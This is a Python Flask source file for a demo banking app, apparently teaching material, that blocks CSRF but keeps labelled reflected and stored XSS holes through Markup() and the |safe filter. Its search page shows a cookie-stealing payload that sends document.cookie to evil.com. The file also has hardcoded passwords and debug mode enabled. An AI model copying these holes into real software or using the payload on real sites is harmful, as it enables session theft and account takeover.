from flask import Flask, request, render_template_string, session, redirect, url_for, jsonify, abort, Markup
import secrets

app = Flask(__name__)
app.secret_key = secrets.token_hex(16)
# Configure session cookie with SameSite attribute for additional CSRF protection
# 'Lax' provides CSRF protection while allowing top-level navigation
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'
app.config['SESSION_COOKIE_HTTPONLY'] = True  # Prevent XSS attacks from reading the cookie

# In-memory user database (for demo purposes)
users = {
    'alice': {
        'password': 'password123',
        'email': 'alice@example.com',
        'balance': 1000.00,
        'notes': []
    },
    'bob': {
        'password': 'password123',
        'email': 'bob@example.com',
        'balance': 500.00,
        'notes': []
    }
}

def get_or_create_csrf_token():
    """Generate and store CSRF token in session if not exists"""
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_hex(16)
    return session['csrf_token']

def validate_csrf_token():
    """Validate CSRF token from request"""
    token = request.form.get('csrf_token')
    session_token = session.get('csrf_token')
    if not token or not session_token or token != session_token:
        abort(403)

@app.errorhandler(403)
def csrf_error(error):
    """Handle CSRF token validation errors"""
    return render_template_string('''
        <!DOCTYPE html>
        <html>
        <head><title>Forbidden</title></head>
        <body>
            <h1>403 Forbidden</h1>
            <p style="color: red;">Invalid or missing CSRF token. This request has been blocked for security reasons.</p>
            <a href="/">Return to Home</a>
        </body>
        </html>
    ''', error=error), 403

@app.route('/')
def index():
    if 'username' in session:
        user = users.get(session['username'])
        csrf_token = get_or_create_csrf_token()
        return render_template_string('''
            <!DOCTYPE html>
            <html>
            <head>
                <title>Banking App - Dashboard</title>
                <style>
                    body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
                    .user-info { background: #e3f2fd; padding: 20px; border-radius: 5px; margin: 20px 0; }
                    .success { background: #e8f5e9; padding: 15px; border-left: 4px solid #4caf50; margin: 20px 0; }
                    .actions { margin: 20px 0; }
                    button { padding: 10px 20px; margin: 5px; cursor: pointer; }
                    .logout { background: #f44336; color: white; border: none; border-radius: 3px; }
                </style>
            </head>
            <body>
                <h1>Welcome, {{ username }}!</h1>
                <div class="user-info">
                    <h2>Account Information</h2>
                    <p><strong>Email:</strong> {{ user.email }}</p>
                    <p><strong>Balance:</strong> ${{ "%.2f"|format(user.balance) }}</p>
                </div>
                <div class="success">
                    <h3>✅ Security Status</h3>
                    <p>This application is <strong>PROTECTED</strong> against CSRF attacks!</p>
                    <p>All state-changing requests require valid CSRF token validation.</p>
                </div>
                <div class="actions">
                    <h3>Actions</h3>
                    <form method="POST" action="/change-email" style="display: inline;">
                        <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
                        <input type="hidden" name="new_email" value="hacked@evil.com">
                        <button type="submit" style="background: #ff9800; color: white; border: none; border-radius: 3px;">Change Email (Protected)</button>
                    </form>
                    <form method="POST" action="/transfer" style="display: inline;">
                        <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
                        <input type="hidden" name="amount" value="100">
                        <input type="hidden" name="to" value="attacker">
                        <button type="submit" style="background: #f44336; color: white; border: none; border-radius: 3px;">Transfer Money (Protected)</button>
                    </form>
                </div>
                <div class="actions">
                    <h3>Search Transactions</h3>
                    <form method="GET" action="/search" style="display: block; margin: 10px 0;">
                        <input type="text" name="query" placeholder="Search transactions..." style="width: 300px; padding: 8px; margin-right: 10px;">
                        <button type="submit" style="background: #2196F3; color: white; border: none; border-radius: 3px; padding: 8px 20px; cursor: pointer;">Search</button>
                    </form>
                    <p style="font-size: 0.9em; color: #666; margin-top: 5px;">
                        ⚠️ <strong>Warning:</strong> This search feature is vulnerable to XSS attacks!
                    </p>
                </div>
                <div class="actions">
                    <h3>Transaction Notes</h3>
                    <form method="POST" action="/add-note" style="display: block; margin: 10px 0;">
                        <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
                        <textarea name="note" placeholder="Add a note about a transaction..." style="width: 100%; padding: 8px; min-height: 60px; margin-bottom: 10px; box-sizing: border-box;" required></textarea>
                        <button type="submit" style="background: #4caf50; color: white; border: none; border-radius: 3px; padding: 8px 20px; cursor: pointer;">Add Note</button>
                    </form>
                    <p style="font-size: 0.9em; color: #666; margin-top: 5px;">
                        ⚠️ <strong>Warning:</strong> Notes are stored and displayed without sanitization - vulnerable to stored XSS!
                    </p>
                    {% if user.notes %}
                    <div style="margin-top: 20px; background: #f9f9f9; padding: 15px; border-radius: 5px;">
                        <h4>Your Notes:</h4>
                        {% for note in user.notes %}
                        <div style="background: white; padding: 10px; margin: 10px 0; border-left: 3px solid #2196F3;">
                            {{ note|safe }}
                        </div>
                        {% endfor %}
                    </div>
                    {% endif %}
                </div>
                <form method="POST" action="/logout">
                    <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
                    <button type="submit" class="logout">Logout</button>
                </form>
            </body>
            </html>
        ''', username=session['username'], user=user, csrf_token=csrf_token)
    csrf_token = get_or_create_csrf_token()
    return render_template_string('''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Banking App - Login</title>
            <style>
                body { font-family: Arial, sans-serif; max-width: 400px; margin: 100px auto; padding: 20px; }
                form { background: #f5f5f5; padding: 30px; border-radius: 5px; }
                input { width: 100%; padding: 10px; margin: 10px 0; box-sizing: border-box; }
                button { width: 100%; padding: 10px; background: #2196F3; color: white; border: none; border-radius: 3px; cursor: pointer; }
                .info { background: #fff3cd; padding: 15px; border-radius: 5px; margin-bottom: 20px; }
            </style>
        </head>
        <body>
            <h1>Banking App</h1>
            <div class="info">
                <strong>Demo Accounts:</strong><br>
                Username: alice, Password: password123<br>
                Username: bob, Password: password123
            </div>
            <form method="POST" action="/login">
                <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
                <input type="text" name="username" placeholder="Username" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Login</button>
            </form>
        </body>
        </html>
    ''', csrf_token=csrf_token)

@app.route('/login', methods=['POST'])
def login():
    validate_csrf_token()
    username = request.form.get('username')
    password = request.form.get('password')
    
    if username in users and users[username]['password'] == password:
        session['username'] = username
        # Generate new CSRF token after login
        get_or_create_csrf_token()
        return redirect(url_for('index'))
    return render_template_string('''
        <!DOCTYPE html>
        <html>
        <head><title>Login Failed</title></head>
        <body>
            <h1>Login Failed</h1>
            <p>Invalid username or password.</p>
            <a href="/">Try again</a>
        </body>
        </html>
    ''')

@app.route('/logout', methods=['POST'])
def logout():
    validate_csrf_token()
    session.pop('username', None)
    session.pop('csrf_token', None)
    return redirect(url_for('index'))

@app.route('/change-email', methods=['POST'])
def change_email():
    if 'username' not in session:
        return jsonify({'error': 'Not authenticated'}), 401
    validate_csrf_token()
    
    new_email = request.form.get('new_email')
    if new_email:
        users[session['username']]['email'] = new_email
        return render_template_string('''
            <!DOCTYPE html>
            <html>
            <head><title>Email Changed</title></head>
            <body>
                <h1>Email Changed Successfully!</h1>
                <p>Your email has been changed to: <strong>{{ email }}</strong></p>
                <p style="color: green;">✅ This action is protected against CSRF attacks!</p>
                <a href="/">Return to Dashboard</a>
            </body>
            </html>
        ''', email=new_email)
    return redirect(url_for('index'))

@app.route('/transfer', methods=['POST'])
def transfer():
    if 'username' not in session:
        return jsonify({'error': 'Not authenticated'}), 401
    validate_csrf_token()
    
    amount = float(request.form.get('amount', 0))
    to_user = request.form.get('to')
    
    if amount > 0 and to_user:
        user = users.get(session['username'])
        if user['balance'] >= amount:
            user['balance'] -= amount
            if to_user in users:
                users[to_user]['balance'] += amount
            
            return render_template_string('''
                <!DOCTYPE html>
                <html>
                <head><title>Transfer Completed</title></head>
                <body>
                    <h1>Transfer Completed!</h1>
                    <p>Transferred ${{ amount }} to {{ to_user }}</p>
                    <p style="color: green;">✅ This action is protected against CSRF attacks!</p>
                    <a href="/">Return to Dashboard</a>
                </body>
                </html>
            ''', amount=amount, to_user=to_user)
    
    return redirect(url_for('index'))

# VULNERABLE: Stored XSS - User input is stored and displayed without sanitization
@app.route('/add-note', methods=['POST'])
def add_note():
    if 'username' not in session:
        return jsonify({'error': 'Not authenticated'}), 401
    validate_csrf_token()
    
    note = request.form.get('note', '')
    if note:
        # VULNERABILITY: Storing user input without sanitization - vulnerable to stored XSS
        # The note will be displayed later using |safe filter, allowing script execution
        users[session['username']]['notes'].append(Markup(note))
    
    return redirect(url_for('index'))

# VULNERABLE: Reflected XSS - User input is reflected without sanitization
@app.route('/search')
def search():
    if 'username' not in session:
        return redirect(url_for('index'))
    
    query = request.args.get('query', '')
    
    # VULNERABILITY: Using Markup() to mark user input as safe HTML - vulnerable to XSS
    # This allows malicious scripts to be injected and executed in the browser
    safe_query = Markup(query)
    
    return render_template_string('''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Search Results - Banking App</title>
            <style>
                body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
                .warning { background: #ffebee; padding: 15px; border-left: 4px solid #f44336; margin: 20px 0; }
                .results { background: #f5f5f5; padding: 20px; border-radius: 5px; margin: 20px 0; }
                .search-box { margin: 20px 0; }
                input { width: 300px; padding: 8px; margin-right: 10px; }
                button { background: #2196F3; color: white; border: none; border-radius: 3px; padding: 8px 20px; cursor: pointer; }
                a { color: #2196F3; text-decoration: none; }
                .example { background: #fff3cd; padding: 15px; border-radius: 5px; margin: 20px 0; font-size: 0.9em; }
            </style>
        </head>
        <body>
            <h1>Transaction Search</h1>
            <div class="warning">
                <h3>⚠️ XSS Vulnerability</h3>
                <p>This search feature is <strong>VULNERABLE</strong> to Cross-Site Scripting (XSS) attacks!</p>
                <p>The search query is displayed without proper sanitization (using Markup() which disables escaping).</p>
            </div>
            <div class="example">
                <strong>Example XSS Payload:</strong> <code>&lt;script&gt;alert('XSS!')&lt;/script&gt;</code><br>
                <strong>Or steal cookies:</strong> <code>&lt;script&gt;document.location='http://evil.com/steal?cookie='+document.cookie&lt;/script&gt;</code>
            </div>
            <div class="search-box">
                <form method="GET" action="/search">
                    <input type="text" name="query" placeholder="Search transactions..." value="{{ query }}">
                    <button type="submit">Search</button>
                </form>
            </div>
            <div class="results">
                <h2>Search Results for: {{ safe_query }}</h2>
                <p>No transactions found matching your search.</p>
                <p><em>Try searching for: "payment", "transfer", or "deposit"</em></p>
            </div>
            <p><a href="/">← Return to Dashboard</a></p>
        </body>
        </html>
    ''', query=query, safe_query=safe_query)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
